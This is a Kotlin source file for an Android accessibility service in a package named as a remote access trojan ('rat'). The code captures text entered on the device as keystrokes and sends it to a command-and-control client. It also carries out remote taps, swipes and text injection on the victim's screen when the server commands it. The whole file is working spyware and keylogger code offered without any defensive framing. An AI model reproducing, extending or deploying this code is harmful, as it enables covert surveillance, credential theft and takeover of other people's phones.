package com.cyberneurova.rat.services

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.graphics.Path
import android.os.Bundle
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.launch
import com.cyberneurova.rat.core.C2Client
import com.cyberneurova.rat.core.ConfigManager
import org.json.JSONObject

class AccessibilityController : AccessibilityService(), C2Client.CommandListener {

    private var c2Client: C2Client? = null
    private val serviceScope = CoroutineScope(Dispatchers.Main)
    private var keystrokeLogJob: Job? = null

    companion object {
        var instance: AccessibilityController? = null
            private set
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        ConfigManager.init(applicationContext)
        
        // Initialize C2 Client specifically for this service context if not already done globally
        // Note: In a real app, you might share a singleton C2Client. Here we instantiate locally for simplicity.
        c2Client = C2Client(serviceScope)
        c2Client!!.setListener(this)
        
        // If app is active, ensure connection is alive
        if (ConfigManager.isActive()) {
            c2Client!!.connect()
        }
        
        // Start listening for accessibility events (keystrokes)
        startKeystrokeLogging()
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return

        // Log Keystrokes (TYPE_VIEW_TEXT_CHANGED)
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text?.firstOrNull()?.toString() ?: ""
            if (text.isNotEmpty()) {
                sendKeystroke(text)
            }
        }
    }

    override fun onInterrupt() {
        stopKeystrokeLogging()
    }

    private fun startKeystrokeLogging() {
        keystrokeLogJob?.cancel()
        keystrokeLogJob = serviceScope.launch {
            // Continuous logging is handled by onAccessibilityEvent
        }
    }

    private fun stopKeystrokeLogging() {
        keystrokeLogJob?.cancel()
    }

    private fun sendKeystroke(char: String) {
        val payload = JSONObject().apply {
            put("type", "keystroke")
            put("char", char)
            put("timestamp", System.currentTimeMillis())
        }
        c2Client?.sendData(payload)
    }

    // --- Remote Control Methods (Called from C2 Commands) ---

    fun performTap(x: Float, y: Float) {
        val path = Path().apply { moveTo(x, y) }
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 100))
            .build()
        dispatchGesture(gesture, null, null)
    }

    fun performSwipe(x1: Float, y1: Float, x2: Float, y2: Float, durationMs: Long = 300) {
        val path = Path().apply {
            moveTo(x1, y1)
            lineTo(x2, y2)
        }
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, durationMs))
            .build()
        dispatchGesture(gesture, null, null)
    }

    fun injectText(text: String) {
        val root = rootInActiveWindow
        if (root != null) {
            // Find focusable editable field
            val focused = findFocusableEditable(root)
            if (focused != null) {
                val args = Bundle()
                args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
                focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
            }
        }
    }

    private fun findFocusableEditable(node: AccessibilityNodeInfo): AccessibilityNodeInfo? {
        if (node.isEditable && node.isFocused) return node
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            val result = findFocusableEditable(child)
            if (result != null) return result
        }
        return null
    }

    override fun onCommandReceived(command: JSONObject) {
        val action = command.optString("action")
        when (action) {
            "tap" -> {
                val x = command.optDouble("x")
                val y = command.optDouble("y")
                performTap(x.toFloat(), y.toFloat())
            }
            "swipe" -> {
                val x1 = command.optDouble("x1")
                val y1 = command.optDouble("y1")
                val x2 = command.optDouble("x2")
                val y2 = command.optDouble("y2")
                performSwipe(x1.toFloat(), y1.toFloat(), x2.toFloat(), y2.toFloat())
            }
            "type" -> {
                val text = command.optString("text")
                injectText(text)
            }
        }
    }

    override fun onConnectionStatusChanged(status: Boolean) {
        // Handle status updates
    }

    override fun onDestroy() {
        super.onDestroy()
        instance = null
        c2Client?.disconnect()
        serviceScope.cancel()
    }
}
